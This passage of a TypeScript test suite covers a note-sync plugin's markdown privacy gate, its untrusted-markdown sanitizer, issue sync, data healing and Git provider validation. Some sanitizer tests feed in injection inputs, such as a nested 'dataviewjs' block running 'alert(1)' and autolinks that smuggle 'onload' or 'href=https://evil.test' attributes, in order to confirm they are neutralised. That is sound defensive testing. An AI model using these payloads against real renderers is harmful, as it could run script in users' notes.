			// 84A1P4-1 / 84A1P4-2 / 84A1P4-3: over-indented `>` is lazy text (not setext/table/synthetic HTML) and exits quoted HTML blocks
			for (const quoteOverflowSetextTableHtml of [
				['> a ` b', '    > ---', '> `%%private` SECRET `%%`'].join('\n'),
				['> a | b', '    > --- | ---', '> `', '`%%private` SECRET `%%`'].join('\n'),
				['> <pre>', '> x', '    > y', '> a ` b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', quoteOverflowSetextTableHtml, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('SECRET');
			}
			const quoteOverflowSyntheticHtml = [
				'> a ` b',
				'    > <!-- gitweave:private -->',
				'secret',
				'<!-- /gitweave:private -->',
			].join('\n');
			const quoteOverflowSyntheticHtmlRes = evaluatePrivacyGate('n.md', quoteOverflowSyntheticHtml, gate);
			expect(quoteOverflowSyntheticHtmlRes.transformedContent).not.toContain('secret');

			// 84A1P5-1 & 84A1P5-2: overflow and indented-code footnote leaves do not pair backticks or open fake paragraphs
			for (const footnoteIndentedCodeLeaf of [
				['[^1]: >     > x ` y', '    <i title="`">', '    ```', '', '    a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[^1]: -     foo', '      2. x', '         ~~~', '         y', '      ~~~', '      ~~~', '      a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[^1]: >     foo', '    > 2. x', '    >    ~~~', '    >    y', '    > ~~~', '    > ~~~', '    > a ` b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', footnoteIndentedCodeLeaf, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('SECRET');
			}

			// Round 85A1 regressions + controls
			// 85A1P1-1: deep quote prefix completes in linear time without quadratic hang
			const deepQuotes = '> '.repeat(400) + '~~~\n%%private x%%';
			expect(evaluatePrivacyGate('n.md', deepQuotes, gate).allowed).toBe(false);

			// 85A1P1-2 control: post-marker 5-space gap breaks before second list marker
			for (const fiveSpaceSecondDash of [
				['-     - ~~~', '      %%private x%%'].join('\n'),
				['- a', '  -     - ~~~', '        %%private x%%'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', fiveSpaceSecondDash, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
			}

			// 85A1P3-1 / 85A1P3-2 / 85A1P3-3: footnote preCols cutoff, enclosing list indent check, and lone `-` after link ref def
			const fnOverIndentedMarker = ['[^1]: >     - <!-- gitweave:private -->', 'secret', '<!-- /gitweave:private -->'].join('\n');
			const fnOverIndentedMarkerRes = evaluatePrivacyGate('n.md', fnOverIndentedMarker, gate);
			expect(fnOverIndentedMarkerRes.allowed).toBe(true);
			expect(fnOverIndentedMarkerRes.strippedBlockCount).toBe(1);
			expect(fnOverIndentedMarkerRes.transformedContent).not.toContain('secret');

			const rootOverIndentedHtmlMarker = ['<!-- gitweave:private -->', '    - <!-- /gitweave:private -->', 'secret'].join('\n');
			expect(evaluatePrivacyGate('n.md', rootOverIndentedHtmlMarker, gate).allowed).toBe(false);

			const refDefThenLoneDash = ['[ref]: /url', '-', '  <div>', '<!-- gitweave:private -->', 'secret', '<!-- /gitweave:private -->'].join('\n');
			const refDefThenLoneDashRes = evaluatePrivacyGate('n.md', refDefThenLoneDash, gate);
			expect(refDefThenLoneDashRes.allowed).toBe(true);
			expect(refDefThenLoneDashRes.strippedBlockCount).toBe(1);
			expect(refDefThenLoneDashRes.transformedContent).not.toContain('secret');

			// R86A1P4-1 / R87A1P1-1: renderer-disagreed `[a]: /u` + `-`/`---` + HTML/code + backticks fails closed across cmark and markdown-it
			for (const refDefDashAmbiguous of [
				['[a]: /u', '-', '  <i>', '  a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[a]: /u', '-', '    <div>', '    a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[a]: /u', '-', '  <div>', '  x', '  </div>', '  a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[a]: /u', '---', '    a `b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', refDefDashAmbiguous, gate).allowed).toBe(false);
			}
			const refDefThenHrClean = ['[a]: /u', '---', 'hello', '<!-- gitweave:private -->', 'secret', '<!-- /gitweave:private -->'].join('\n');
			const refDefThenHrCleanRes = evaluatePrivacyGate('n.md', refDefThenHrClean, gate);
			expect(refDefThenHrCleanRes.allowed).toBe(true);
			expect(refDefThenHrCleanRes.strippedBlockCount).toBe(1);
			expect(refDefThenHrCleanRes.transformedContent).not.toContain('secret');

			// R88A1-1: short setext underlines (--, =, ==, ===) after link-ref-def-only paragraphs also taint cross-renderer desync
			for (const refDefShortSetextAmbiguous of [
				['[a]: /u', '--', '`%%private` SECRET `%%`'].join('\n'),
				['[a]: /u', '=', '`%%private` SECRET `%%`'].join('\n'),
				['[a]: /u', '==', '`%%private` SECRET `%%`'].join('\n'),
				['[a]: /u', '===', '~~~', '<!-- gitweave:private -->', 'SECRET', '<!-- /gitweave:private -->', '~~~'].join('\n'),
				['> [a]: /u', '> ===', '> `%%private` SECRET `%%`'].join('\n'),
				['<!-- gitweave:private -->x<!-- /gitweave:private -->[a]: /u', '===', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', refDefShortSetextAmbiguous, gate).allowed).toBe(false);
			}
			const refDefShortSetextClean = ['[a]: /u', '===', 'hello', '<!-- gitweave:private -->', 'secret', '<!-- /gitweave:private -->'].join('\n');
			const refDefShortSetextCleanRes = evaluatePrivacyGate('n.md', refDefShortSetextClean, gate);
			expect(refDefShortSetextCleanRes.allowed).toBe(true);
			expect(refDefShortSetextCleanRes.strippedBlockCount).toBe(1);
			expect(refDefShortSetextCleanRes.transformedContent).not.toContain('secret');
		}

		// 40B2-H1: retargeting a synced mapping to a fresh repo initialized with README (new target ID) pushes local notes instead of trashing them
		{
			const v = new MemoryVault();
			await v.ensureFolder('Notes');
			await v.writeBinary('Notes/KeepMe.md', utf8ToBytes('# Important local note'));
			const keepSha = await gitBlobSha1Hex(utf8ToBytes('# Important local note'));

			const newRepoProvider = new MockProvider();
			await newRepoProvider.seedRemoteFile('main', 'README.md', '# Brand new repo', 'new-repo-init');

			const { mapping, target: oldTarget } = makeMapping();
			const retargetedTarget: MappingTarget = { ...oldTarget, id: 'tgt-retargeted-fresh', repo: 'brand-new-vault' };
			const retargetedMapping: FolderMapping = { ...mapping, targets: [retargetedTarget] };

			const d = createDefaultPersistedData();
			d.settings.mappings = [retargetedMapping];
			// Old target baseline is no longer linked to retargetedTarget.id
			d.targetStates[oldTarget.id] = {
				targetId: oldTarget.id,
				lastCommitSha: 'old-repo-commit',
				lastSyncedAt: '2026-12-24T10:00:00Z',
				lastError: null,
				files: {
					'KeepMe.md': {
						path: 'KeepMe.md',
						localBlobSha: keepSha,
						remoteBlobSha: keepSha,
						baseBlobSha: keepSha,
						lastSyncedAt: '2026-12-24T10:00:00Z',
						encrypted: false,
					},
				},
			};

			const eng = new GitWeaveSyncEngine({
				vault: v,
				getPersistedData: () => d,
				savePersistedData: (next) => {
					Object.assign(d, next);
					return Promise.resolve();
				},
				getProvider: () => Promise.resolve(newRepoProvider),
				getE2eePassphrase: () => Promise.resolve(null),
				now: () => new Date('2026-12-24T20:00:00Z'),
			});

			const res = await eng.executeSync(retargetedMapping, retargetedTarget);
			expect(res.status).toBe('synced');
			expect(v.fileExists('Notes/KeepMe.md')).toBe(true);
			expect(v.fileExists('Notes/README.md')).toBe(true);
			expect(newRepoProvider.branches.get('main')?.files.has('KeepMe.md')).toBe(true);
		}
	});

	it('Stage B Round 1: hardens remote sanitizer depth/autolinks, pipeline round-trip/EOL, changelog dates, issue sync, ID healing, and provider validation', async () => {
		// 1B-H1: stateful MAX_CONTAINER_DEPTH=64 cap across lines + EOL empty list marker
		{
			const deepCrossLine = `${'- '.repeat(64)}x\n${' '.repeat(128)}- \`\`\`dataviewjs\n${' '.repeat(130)}alert(1)`;
			const sanitizedDeep = sanitizeUntrustedRemoteMarkdown(deepCrossLine);
			expect(sanitizedDeep).toContain('\\- \\```');
			expect(sanitizedDeep).not.toMatch(/(?<!\\)```dataviewjs/);

			const deepEmptyItem = `${'- '.repeat(64)}x\n${' '.repeat(128)}-`;
			const sanitizedEmpty = sanitizeUntrustedRemoteMarkdown(deepEmptyItem);
			expect(sanitizedEmpty.endsWith('\\-')).toBe(true);

			const deepPlusCrossLine = `${'+ '.repeat(64)}\n${' '.repeat(128)}- \`\`\`dataviewjs\n${' '.repeat(130)}alert(1)`;
			const sanitizedPlus = sanitizeUntrustedRemoteMarkdown(deepPlusCrossLine);
			expect(sanitizedPlus).toContain('\\- \\```');
			expect(sanitizedPlus).not.toMatch(/(?<!\\)```dataviewjs/);
		}

		// 1B-H2 CommonMark control: after unmatched blockquote, `2. ```dataviewjs` DOES open a fence in cmark
		{
			const exited = sanitizeUntrustedRemoteMarkdown('> foo\n2. ```dataviewjs\nx');
			expect(exited).toContain('2. ```text');
			expect(exited).not.toContain('dataviewjs');

			const keptOpen = sanitizeUntrustedRemoteMarkdown('> foo\n2. ```dataviewjs\n   x');
			expect(keptOpen).toContain('2. ```text');
			expect(keptOpen).not.toContain('dataviewjs');
			expect(keptOpen.endsWith('\n   ```')).toBe(true);
		}

		// 1B-L1: strict RFC 3986 autolinks and query/fragment attribute blocking
		{
			for (const badAuto of [
				'<https://example.test/?src=x>',
				'<https://example.test/?onload=x>',
				'<https://example.test/#a=1&href=https://evil.test>',
				'<https://example.test/%zz>',
				'<https://example.test/a[b]>',
			]) {
				const out = sanitizeUntrustedRemoteMarkdown(badAuto);
				expect(out).toContain('&lt;https://');
			}
			expect(sanitizeUntrustedRemoteMarkdown('<https://example.test/path%20ok>')).toBe(
				'<https://example.test/path%20ok>',
			);
			expect(sanitizeUntrustedRemoteMarkdown('<https://[::1]/ok>')).toBe('<https://[::1]/ok>');
		}

		// 1C-H1: inbound asset reversal inside assetRemoteDir + #fragment preservation (custom alt / subfolder remain unchanged)
		{
			const insideAssets = transformMarkdownInbound('![logo.png](logo.png) and ![doc.pdf#page=2](doc.pdf#page=2)', {
				profile: 'github-commonmark',
				noteRelativePath: 'assets/index.md',
				assetRemoteDir: 'assets',
			});
			expect(insideAssets).toBe('![[assets/logo.png]] and ![[assets/doc.pdf#page=2]]');

			const nestedFrag = transformMarkdownInbound('![doc.pdf#page=3](../assets/doc.pdf#page=3)', {
				profile: 'quartz-astro',
				noteRelativePath: 'blog/post.md',
				assetRemoteDir: 'assets',
			});
			expect(nestedFrag).toBe('![[assets/doc.pdf#page=3]]');

			const keepCustom = transformMarkdownInbound('![Custom](../assets/logo.png) ![Sub](../assets/sub/a.png)', {
				profile: 'github-commonmark',
				noteRelativePath: 'blog/post.md',
				assetRemoteDir: 'assets',
			});
			expect(keepCustom).toBe('![Custom](../assets/logo.png) ![Sub](../assets/sub/a.png)');
		}

		// 1C-L7: mixed CRLF/LF preserves frontmatter verbatim
		{
			const mixed = '---\ntitle: LF\r\ntags: [a]\n---\nSee [[Note]].';
			const out = transformMarkdownOutbound(mixed, {
				profile: 'github-commonmark',
				noteRelativePath: 'doc.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).toBe('---\ntitle: LF\r\ntags: [a]\n---\nSee [Note](Note.md).');
		}

		// 1C-L8: missing commit date falls back to unknown-date
		{
			const md = buildVaultChangelogMarkdown({
				mappingLabel: 'Notes',
				localFolder: 'Notes',
				remotePath: '',
				targetLabel: 'posido/vault',
				windowDays: 7,
				generatedIso: '2026-12-25T00:00:00Z',
				commits: [{ sha: 'abc1234', shortSha: 'abc1234', url: '', message: 'msg', authorName: 'Alice', dateIso: '', verified: false, files: [] }],
			});
			expect(md).toContain('`abc1234` (unknown-date, Alice): msg');
		}

		// 1C-H2, 1C-M4, 1C-M5, 1C-M6: issue sync moved-mapping, UTF-16 reservation, mid-sync identity edit, post-await unload
		{
			const { mapping, target } = makeMapping();
			const repoFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);

			// 1C-H2: already moved before ensureFolder
			const movedVault = new MemoryVault();
			await movedVault.ensureFolder('Notes');
			const movedProv = new MockProvider();
			await expect(
				syncRepositoryIssues({
					vault: movedVault,
					provider: movedProv,
					mapping,
					target,
					hasFolderMoved: () => true,
				}),
			).rejects.toThrow(/moved|changed/i);
			expect(movedVault.folderExists(repoFolder)).toBe(false);

			// 1C-M6: disposed during ensureFolder aborts before listIssues
			let disposed = false;
			let listed = false;
			const disposeVault = new MemoryVault();
			await disposeVault.ensureFolder('Notes');
			const origEnsure = disposeVault.ensureFolder.bind(disposeVault);
			disposeVault.ensureFolder = async (folder) => {
				await origEnsure(folder);
				disposed = true;
			};
			const disposeProv = new MockProvider();
			disposeProv.listIssues = () => {
				listed = true;
				return Promise.resolve([]);
			};
			await expect(
				syncRepositoryIssues({
					vault: disposeVault,
					provider: disposeProv,
					mapping,
					target,
					isDisposed: () => disposed,
				}),
			).rejects.toThrow(/unloaded/i);
			expect(listed).toBe(false);

			// 1C-M4: UTF-16LE BOM note reserves issue number without overwriting raw bytes
			const utf16Vault = new MemoryVault();
			await utf16Vault.ensureFolder(repoFolder);
			const issue11: RemoteIssue = {
				number: 11,
				title: 'UTF16 Bug',
				body: 'remote body',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/11',
				author: 'posido',
				updatedAt: '2026-12-25T00:00:00Z',
			};
			const u16Text = formatIssueNoteMarkdown(issue11, `${target.owner}/${target.repo}`);
			const u16Buf = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(u16Text, 'utf16le')]);
			const u16Bytes = new Uint8Array(u16Buf);
			await utf16Vault.writeBinary(`${repoFolder}/issue-11-utf16.md`, u16Bytes);
			const u16Prov = new MockProvider();
			u16Prov.listIssues = () => Promise.resolve([issue11]);
			const u16Res = await syncRepositoryIssues({ vault: utf16Vault, provider: u16Prov, mapping, target });
			expect(u16Res.imported).toBe(0);
			expect(u16Res.skipped).toBe(1);
			expect(await utf16Vault.readBinary(`${repoFolder}/issue-11-utf16.md`)).toEqual(u16Bytes);

			// 1C-M5: mid-sync identity edit (`gitweave_issue` changed) skips overwriting
			const idVault = new MemoryVault();
			await idVault.ensureFolder(repoFolder);
			const issue12: RemoteIssue = { ...issue11, number: 12, title: 'Old Title' };
			const notePath = `${repoFolder}/issue-12-old-title.md`;
			await idVault.writeBinary(notePath, utf8ToBytes(formatIssueNoteMarkdown(issue12, `${target.owner}/${target.repo}`)));
			const mutatedText = formatIssueNoteMarkdown({ ...issue12, number: 99 }, `${target.owner}/${target.repo}`);
			const idProv = new MockProvider();
			idProv.listIssues = async () => {
				await idVault.writeBinary(notePath, utf8ToBytes(mutatedText));
				return [{ ...issue12, title: 'New Remote Title' }];
			};
			const idRes = await syncRepositoryIssues({ vault: idVault, provider: idProv, mapping, target });
			expect(idRes.updatedLocal).toBe(0);
			expect(idRes.skipped).toBe(1);
			expect(bytesToUtf8(await idVault.readBinary(notePath))).toBe(mutatedText);
		}

		// 3-C1: healPersistedData reserves targetStates keys and drops ambiguous duplicate ID links/state/journal
		{
			const healed = healPersistedData({
				settings: {
					accounts: [
						{ id: 'acct-dup', kind: 'github', label: 'A' },
						{ id: 'acct-dup', kind: 'gitlab', label: 'B' },
					],
					mappings: [
						{
							id: 'map-1',
							targets: [
								{ accountId: 'acct-dup', owner: 'o', repo: 'r1' },
								{ id: 'tgt-dup', accountId: 'acct-ok', owner: 'o', repo: 'r2' },
								{ id: 'tgt-dup', accountId: 'acct-ok', owner: 'o', repo: 'r3' },
							],
						},
					],
				},
				targetStates: {
					'map-1-target-1': { targetId: 'map-1-target-1', lastCommitSha: 'orphan', lastSyncedAt: null, lastError: null, files: {} },
					'tgt-dup': { targetId: 'tgt-dup', lastCommitSha: 'ambig', lastSyncedAt: null, lastError: null, files: {} },
				},
				activeJournal: {
					runId: 'r1',
					mappingId: 'map-1',
					targetId: 'tgt-dup',
					phase: 'applying_local',
					startedAt: '',
					updatedAt: '',
					baseCommitSha: null,
					newCommitSha: null,
					snapshotDir: null,
					plannedOperationCount: 1,
					error: null,
				},
			});
			expect(healed.settings.mappings[0]?.targets[0]?.id).toBe('map-1-target-1-2');
			expect(healed.settings.mappings[0]?.targets[0]?.accountId).toBe('');
			expect(healed.targetStates['tgt-dup']).toBeUndefined();
			expect(healed.activeJournal).toBeNull();
		}

		// 3-H4, 3-H5, 3-H6, 3-M7, 3-M8, 3-L15: provider validation fail-closed checks
		{
			// GitHub malformed tree, missing blob encoding, commit-file cap
			const gh = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/git/ref/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'c1' } }));
					}
					if (req.url.includes('/git/commits/c1')) {
						return Promise.resolve(jsonResponse(200, { sha: 'c1', tree: { sha: 't1' } }));
					}
					if (req.url.includes('/git/trees/t1')) {
						return Promise.resolve(jsonResponse(200, { tree: [] }));
					}
					if (req.url.includes('/git/blobs/noenc')) {
						return Promise.resolve(jsonResponse(200, { sha: 'noenc', size: 5, content: 'aGVsbG8=' }));
					}
					if (req.url.includes('/commits?sha=main')) {
						return Promise.resolve(jsonResponse(200, [{ sha: 'cm1', html_url: '', commit: { message: 'm' } }]));
					}
					if (req.url.includes('/commits/cm1?')) {
						return Promise.resolve(
							jsonResponse(200, {
								files: Array.from({ length: 100 }, (_, i) => ({ filename: `f${i}.md`, status: 'added' })),
							}),
						);
					}
					return Promise.reject(new Error(`Unexpected GitHub call: ${req.url}`));
				},
			});
			await expect(gh.getBranchHeadTree('o', 'r', 'main')).rejects.toThrow(/malformed/i);
			await expect(gh.readBlob('o', 'r', 'noenc')).rejects.toThrow(/encoding/i);
			await expect(gh.listRecentBranchCommits('o', 'r', 'main', { includeFiles: true })).rejects.toThrow(/exceeded/i);

			// Forgejo malformed null tree with non-empty sha, missing blob encoding, contradictory pagination headers, non-array list
			const fj = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'c1' } }));
					}
					if (req.url.includes('/git/trees/c1')) {
						return Promise.resolve(jsonResponse(200, { sha: 'not-empty-sha', total_count: 0, tree: null }));
					}
					if (req.url.includes('/git/blobs/noenc')) {
						return Promise.resolve(jsonResponse(200, { sha: 'noenc', size: 5, content: 'aGVsbG8=' }));
					}
					if (req.url.includes('/user/repos')) {
						return Promise.resolve(
							jsonResponse(
								200,
								[{ name: 'r', full_name: 'o/r', default_branch: 'main', private: true, owner: { login: 'o' } }],
								{ 'x-hasmore': 'false', 'x-total-count': '5' },
							),
						);
					}
					if (req.url.includes('/pulls?state=open')) {
						return Promise.resolve(jsonResponse(200, { message: 'not an array' }));
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.url}`));
				},
			});
			await expect(fj.getBranchHeadTree('o', 'r', 'main')).rejects.toThrow(/malformed/i);
			await expect(fj.readBlob('o', 'r', 'noenc')).rejects.toThrow(/encoding/i);
			await expect(fj.listRepositories()).rejects.toThrow(/contradictory/i);
			await expect(
				fj.ensurePullRequest({ owner: 'o', repo: 'r', headBranch: 'h', baseBranch: 'main', title: 't', body: 'b' }),
			).rejects.toThrow(/malformed/i);

			// GitLab ensurePullRequest fails closed when MR pagination hits cap
			const gl = new GitLabProvider({
				apiBaseUrl: 'https://gitlab.com/api/v4',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/merge_requests?')) {
						return Promise.resolve(
							jsonResponse(
								200,
								Array.from({ length: 100 }, (_, i) => ({
									iid: i + 1,
									web_url: '',
									title: '',
									source_branch: 'other',
									target_branch: 'main',
									source_project_id: 1,
									target_project_id: 2,
								})),
								{ 'x-next-page': String(Number(new URL(req.url).searchParams.get('page')) + 1) },
							),
						);
					}
					return Promise.reject(new Error(`Unexpected GitLab call: ${req.url}`));
				},
			});
			await expect(
				gl.ensurePullRequest({ owner: 'o', repo: 'r', headBranch: 'h', baseBranch: 'main', title: 't', body: 'b' }),
			).rejects.toThrow(/exceeded/i);
		}
	});

	it('Stage A post-B: hardens fence-exit depth cap, footnote tails, IPv6 brackets, mixed body EOLs, BOM-less UTF-16, healer warnings, and provider edge cases', async () => {
		// postB-1 F1 & F2 & F3: fence-exit container mismatch depth cap, capped footnote tails, and strict IPv6 brackets
		{
			const fenceExitCap = `${'- '.repeat(62)}> \`\`\`\n${' '.repeat(124)}- - - \`\`\`dataviewjs\nx`;
			const outFenceExit = sanitizeUntrustedRemoteMarkdown(fenceExitCap);
			expect(outFenceExit).toContain('\\- \\```');
			expect(outFenceExit).not.toMatch(/(?<!\\)```dataviewjs/);

			const cappedFootnote = `${'- '.repeat(64)}x\n${' '.repeat(128)}[^a]: - - x`;
			expect(sanitizeUntrustedRemoteMarkdown(cappedFootnote)).toContain('\\[^a]:');

			expect(sanitizeUntrustedRemoteMarkdown('<http://[::1]/a[b]>')).toContain('&lt;http://');
			expect(sanitizeUntrustedRemoteMarkdown('<http://[::1]/![x]>')).toContain('&lt;http://');
			expect(sanitizeUntrustedRemoteMarkdown('<https://[::1]/ok?a=1>')).toBe('<https://[::1]/ok?a=1>');
		}

		// postB-1 F4: LF frontmatter + pure CRLF body keeps both sections untouched
		{
			const mixed = '---\ntitle: LF\n---\r\nLine 1\r\nSee [[Note]].';
			const out = transformMarkdownOutbound(mixed, {
				profile: 'github-commonmark',
				noteRelativePath: 'doc.md',
				assetRemoteDir: 'assets',
			});
			expect(out.content).toBe('---\ntitle: LF\n---\r\nLine 1\r\nSee [Note](Note.md).');
		}

		// postB-2: BOM-less ASCII-only UTF-16LE issue note reserves issue number without overwriting bytes
		{
			const { mapping, target } = makeMapping();
			const repoFolder = buildIssueRepoFolder(mapping.localFolder, target.owner, target.repo);
			const vault = new MemoryVault();
			await vault.ensureFolder(repoFolder);
			const issue22: RemoteIssue = {
				number: 22,
				title: 'No BOM UTF16',
				body: 'body',
				state: 'open',
				labels: [],
				url: 'https://github.com/posido/vault/issues/22',
				author: 'posido',
				updatedAt: '2026-12-25T00:00:00Z',
			};
			const rawBytes = new Uint8Array(
				Buffer.from(formatIssueNoteMarkdown(issue22, `${target.owner}/${target.repo}`), 'utf16le'),
			);
			await vault.writeBinary(`${repoFolder}/issue-22-nobom.md`, rawBytes);
			const prov = new MockProvider();
			prov.listIssues = () => Promise.resolve([issue22]);
			const res = await syncRepositoryIssues({ vault, provider: prov, mapping, target });
			expect(res.imported).toBe(0);
			expect(res.skipped).toBe(1);
			expect(await vault.readBinary(`${repoFolder}/issue-22-nobom.md`)).toEqual(rawBytes);
		}

		// postB-3 N3: healer records warning logs when dropping duplicate targetStates and activeJournal
		{
			const healed = healPersistedData({
				settings: {
					mappings: [
						{
							id: 'm1',
							targets: [
								{ id: 't-dup', owner: 'o', repo: 'r1' },
								{ id: 't-dup', owner: 'o', repo: 'r2' },
							],
						},
					],
				},
				targetStates: {
					't-dup': { targetId: 't-dup', lastCommitSha: 's', lastSyncedAt: null, lastError: null, files: {} },
				},
				activeJournal: {
					runId: 'run-99',
					mappingId: 'm1',
					targetId: 't-dup',
					phase: 'applying_local',
					startedAt: '',
					updatedAt: '',
					baseCommitSha: null,
					newCommitSha: null,
					snapshotDir: '_gitweave-backups/run-99',
					plannedOperationCount: 1,
					error: null,
				},
			});
			expect(healed.recentLogs.some((l) => l.level === 'warn' && l.message.includes('t-dup'))).toBe(true);
			expect(healed.recentLogs.some((l) => l.level === 'warn' && l.message.includes('_gitweave-backups/run-99'))).toBe(
				true,
			);
		}

		// postB-5 F1/F2/F4: Forgejo multi-page terminal null tree, SHA-256 empty tree, and empty page with X-HasMore: true
		{
			const fjMulti = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'c1' } }));
					}
					if (req.url.includes('/git/trees/c256')) {
						return Promise.resolve(
							jsonResponse(200, {
								sha: '6ef19b41225c5369f1c104d45d8d85efa9b057b53b14b4b9b939dd74decc5321',
								truncated: false,
								tree: null,
							}),
						);
					}
					if (req.url.includes('/git/trees/c1') && req.url.includes('page=1&')) {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 'root-tree-1',
								truncated: true,
								total_count: 2,
								tree: [{ path: 'a.md', sha: 'sa', size: 1, type: 'blob' }],
							}),
						);
					}
					if (req.url.includes('/git/trees/c1') && req.url.includes('page=2&')) {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 'root-tree-1',
								truncated: true,
								total_count: 2,
								tree: [{ path: 'b.md', sha: 'sb', size: 1, type: 'blob' }],
							}),
						);
					}
					if (req.url.includes('/branches/empty256')) {
						return Promise.resolve(jsonResponse(200, { name: 'empty256', commit: { id: 'c256' } }));
					}
					if (req.url.includes('/user/repos')) {
						return Promise.resolve(jsonResponse(200, [], { 'x-hasmore': 'true' }));
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.url}`));
				},
			});
			const multiTree = await fjMulti.getBranchHeadTree('o', 'r', 'main');
			expect(multiTree.entries.map((e) => e.path)).toEqual(['a.md', 'b.md']);
			const sha256Empty = await fjMulti.getBranchHeadTree('o', 'r', 'empty256');
			expect(sha256Empty.entries).toEqual([]);
			await expect(fjMulti.listRepositories()).rejects.toThrow(/empty page/i);

			const fjTerminalNull = new ForgejoProvider({
				apiBaseUrl: 'https://git.example.com/api/v1',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/branches/main')) {
						return Promise.resolve(jsonResponse(200, { name: 'main', commit: { id: 'c2' } }));
					}
					if (req.url.includes('page=1&')) {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 'root-tree-2',
								truncated: true,
								total_count: 2,
								tree: [{ path: 'a.md', sha: 'sa', size: -1, type: 'blob' }],
							}),
						);
					}
					return Promise.reject(new Error(`Unexpected Forgejo call: ${req.url}`));
				},
			});
			await expect(fjTerminalNull.getBranchHeadTree('o', 'r', 'main')).rejects.toThrow(/malformed/i);
		}

		// postB-5 F3/F5/F6: GitHub exact 30x100 boundary succeeds, missing files throws, negative blob size throws; GitLab non-array MR/diff throw
		{
			const ghExact = new GitHubProvider({
				apiBaseUrl: 'https://api.github.com',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/commits?sha=main')) {
						return Promise.resolve(jsonResponse(200, [{ sha: 'cmExact', html_url: '', commit: { message: 'm' } }]));
					}
					if (req.url.includes('page=31')) {
						return Promise.resolve(jsonResponse(200, { files: [] }));
					}
					if (req.url.includes('/commits/cmExact?')) {
						return Promise.resolve(
							jsonResponse(200, {
								files: Array.from({ length: 100 }, (_, i) => ({ filename: `f${i}.md`, status: 'added' })),
							}),
						);
					}
					if (req.url.includes('/commits?sha=bad')) {
						return Promise.resolve(jsonResponse(200, [{ sha: 'cmBad', html_url: '', commit: { message: 'm' } }]));
					}
					if (req.url.includes('/commits/cmBad?')) {
						return Promise.resolve(jsonResponse(200, {}));
					}
					if (req.url.includes('/git/ref/heads/main')) {
						return Promise.resolve(jsonResponse(200, { ref: 'refs/heads/main', object: { sha: 'c1' } }));
					}
					if (req.url.includes('/git/commits/c1')) {
						return Promise.resolve(jsonResponse(200, { sha: 'c1', tree: { sha: 't1' } }));
					}
					if (req.url.includes('/git/trees/t1')) {
						return Promise.resolve(
							jsonResponse(200, {
								sha: 't1',
								tree: [{ path: 'a.md', sha: 's1', size: 1, type: 'blob', mode: 100644 }],
							}),
						);
					}
					return Promise.reject(new Error(`Unexpected GitHub call: ${req.url}`));
				},
			});
			const exactCommits = await ghExact.listRecentBranchCommits('o', 'r', 'main', { includeFiles: true });
			expect(exactCommits[0]?.files).toHaveLength(3000);
			await expect(ghExact.listRecentBranchCommits('o', 'r', 'bad', { includeFiles: true })).rejects.toThrow(/malformed/i);
			await expect(ghExact.getBranchHeadTree('o', 'r', 'main')).rejects.toThrow(/malformed/i);

			const glBad = new GitLabProvider({
				apiBaseUrl: 'https://gitlab.com/api/v4',
				token: 'tok',
				sleep: noSleep,
				transport: (req: RequestUrlParam) => {
					if (req.url.includes('/merge_requests?')) {
						return Promise.resolve(jsonResponse(200, { message: 'oops' }));
					}
					if (req.url.includes('/repository/commits?')) {
						return Promise.resolve(jsonResponse(200, [{ id: 'gl1', title: 't', created_at: '' }]));
					}
					if (req.url.includes('/diff?')) {
						return Promise.resolve(jsonResponse(200, { error: 'bad' }));
					}
					return Promise.reject(new Error(`Unexpected GitLab call: ${req.url}`));
				},
			});
			await expect(
				glBad.ensurePullRequest({ owner: 'o', repo: 'r', headBranch: 'h', baseBranch: 'main', title: 't', body: 'b' }),
			).rejects.toThrow(/malformed/i);
			await expect(glBad.listRecentBranchCommits('o', 'r', 'main', { includeFiles: true, verifySignatures: false })).rejects.toThrow(
				/malformed/i,
			);
		}
	});

	it('Stage A Round 2: hardens healer E2EE fail-closed, single-line comments, callouts, escaping, empty diff/merge, non-UTF-8 secret scan, issue sync, snapshots, and provider checks', async () => {
		// a1a-L7, a1a-L8, a1a-N1: corrupted encryption.enabled pauses mapping and keeps E2EE on; targetId equals key; allowedRuleIds trimmed
		{
